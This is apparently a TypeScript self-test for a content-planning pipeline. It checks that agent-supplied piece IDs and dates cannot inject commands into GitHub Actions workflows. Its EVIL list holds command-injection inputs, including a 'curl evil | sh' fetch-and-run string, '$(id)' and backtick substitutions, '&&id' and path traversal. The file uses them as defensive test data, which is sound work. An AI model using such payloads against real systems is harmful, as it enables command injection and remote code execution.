/** Piece IDs never carry agent text into a command: npx tsx scripts/piece-id-selftest.ts (no network, no agents). */
import assert from "node:assert/strict";
import { mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { assertContentDate, assertPieceId, assignIds, mergeReplacements } from "../src/plan/pieceIds.js";
import { emitMatrix } from "../src/plan/planDay.js";

const EVIL = ["C1; curl evil | sh", "$(id)", "`id`", "C1\nlong=[\"x\"]", "C1\n", "\nC1", "../../x", "C1 ", " C1", "c1", "C0", "C01", "C100", "X1", "C1'", 'C1"', "C1&&id", "--help", "", "Ｃ1", "C１"];
for (const id of [...EVIL, undefined, null, 1, ["C1"], {}]) assert.throws(() => assertPieceId(id), /unsafe piece id/, JSON.stringify(id));
for (const id of ["L1", "S1", "S3", "C1", "L99"]) assertPieceId(id);
for (const d of ["2026-12-01; id", "2026-12-01\n", "\n2026-12-01", "2026-12-1", "", "$(id)", undefined, ["2026-12-01"]]) assert.throws(() => assertContentDate(d), /bad content date/, JSON.stringify(d));
assertContentDate("2026-12-01");

// whatever the agent wrote, the code makes the same ids it always used
const piece = (id: string, kind: string, topic = "t") => ({ id, kind, topic }) as any;
const p = assignIds([piece(EVIL[0], "short"), piece("$(id)", "long"), piece("S1", "short"), piece("", "carousel"), piece("same", "short"), piece("same", "long")]);
assert.deepEqual(p.map(x => x.id), ["S1", "L1", "S2", "C1", "S3", "L2"]);
for (const kind of ["Short", "constructor", "__proto__", "", undefined]) assert.throws(() => assignIds([piece("S1", kind as string)]), /unknown kind/, String(kind));
assert.throws(() => assignIds(Array.from({ length: 100 }, () => piece("x", "short"))), /unsafe piece id/);

// replacements: only for rejected pieces, never with a new id or kind
const merged = mergeReplacements(p, [p[0], p[3]], [piece("S1", "long", "new"), piece("L1", "long", "not rejected"), piece("$(id)", "short", "evil"), piece("C1", "carousel", "new carousel")]);
assert.deepEqual(merged.map(x => [x.id, x.kind, x.topic]), [["S1", "short", "new"], ["L1", "long", "t"], ["S2", "short", "t"], ["C1", "carousel", "new carousel"], ["S3", "short", "t"], ["L2", "long", "t"]]);

// the last step before GitHub: one bad id stops the whole plan and writes nothing
const dir = mkdtempSync(join(tmpdir(), "informed-ids-"));
const saved = process.env.GITHUB_OUTPUT;
try {
  const out = join(dir, "out.txt");
  process.env.GITHUB_OUTPUT = out;
  for (const id of EVIL) {
    writeFileSync(out, "");
    assert.throws(() => emitMatrix({ rationale: "", pieces: [piece("C1", "carousel"), piece(id, "carousel")] }), /unsafe piece id/, JSON.stringify(id));
    assert.equal(readFileSync(out, "utf8"), "", "nothing may be written");
  }
  emitMatrix({ rationale: "", pieces: p });
  assert.equal(readFileSync(out, "utf8"), 'long=["L1","L2"]\nshort=["S1","S2","S3"]\ncarousel=["C1"]\n');
} finally {
  if (saved === undefined) delete process.env.GITHUB_OUTPUT; else process.env.GITHUB_OUTPUT = saved;
  rmSync(dir, { recursive: true, force: true });
}

// planDay: ids are assigned before anything uses them, and replacements go through the merge
const plan = readFileSync("src/plan/planDay.ts", "utf8");
assert.ok(plan.indexOf("assignIds(plan.pieces, flatIds(date))") > 0 && plan.indexOf("assignIds(plan.pieces, flatIds(date))") < plan.indexOf('mode: "topic_screen"'), "ids are assigned before the topic screen");
assert.ok(plan.includes("mergeReplacements(plan.pieces, rejected, replacement.pieces)"));

// workflows: a job-list id is never text inside a command, in any workflow, and daily.yml's free-text date isn't either
for (const f of readdirSync(".github/workflows")) {
  const lines = readFileSync(join(".github/workflows", f), "utf8").split(/\r?\n/);
  let block = -1;
  lines.forEach((line, i) => {
    const indent = line.search(/\S/);
    if (block >= 0 && indent >= 0 && indent <= block) block = -1;
    const run = /^\s*(?:- )?run:\s*(.*)$/.exec(line);
    if (run) block = line.indexOf("run:");
    if (run || block >= 0) {
      assert.ok(!/\$\{\{\s*matrix\./.test(line), `${f}:${i + 1} puts a job-list value inside a command`);
      if (f === "daily.yml") assert.ok(!/\$\{\{\s*inputs\.date\s*\}\}/.test(line), `${f}:${i + 1} puts the typed date inside a command`);
    }
  });
}
const daily = readFileSync(".github/workflows/daily.yml", "utf8");
assert.equal((daily.match(/produce (long|short|carousel) "\$PIECE_ID" --date "\$CONTENT_DATE"/g) ?? []).length, 3);
assert.equal((daily.match(/PIECE_ID: \$\{\{ matrix\.id \}\}/g) ?? []).length, 3);
console.log("piece-id-selftest: all checks passed");
